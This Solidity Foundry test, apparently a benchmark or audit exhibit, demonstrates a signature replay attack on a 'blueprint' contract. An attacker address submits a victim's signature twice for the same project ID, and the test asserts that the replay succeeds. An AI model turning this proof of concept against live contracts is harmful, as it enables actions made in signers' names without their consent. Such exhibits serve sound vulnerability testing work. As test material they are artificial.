// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address attacker = address(0xBAD);
        _attacker(attacker);

        string memory base64RecParam = "data:image/png;base64,testdata";
        string memory serverURL = "https://example.com";
        bytes32 projectId1 = keccak256(abi.encodePacked("ReplayAttackTest1"));

        bytes32 digest1 = blueprint.getRequestProposalDigest(projectId1, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest1);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First use of the victim's signature
        vm.prank(attacker);
        bytes32 requestID1 = blueprint.createProjectIDAndProposalRequestWithSig(
            projectId1, base64RecParam, serverURL, sig
        );

        // Replay the same signature for the same projectId
        vm.prank(attacker);
        bytes32 requestID2 = blueprint.createProjectIDAndProposalRequestWithSig(
            projectId1, base64RecParam, serverURL, sig
        );

        // Harmful outcome: replay succeeded
        assertEq(requestID1, requestID2, "replay failed");
    }
}
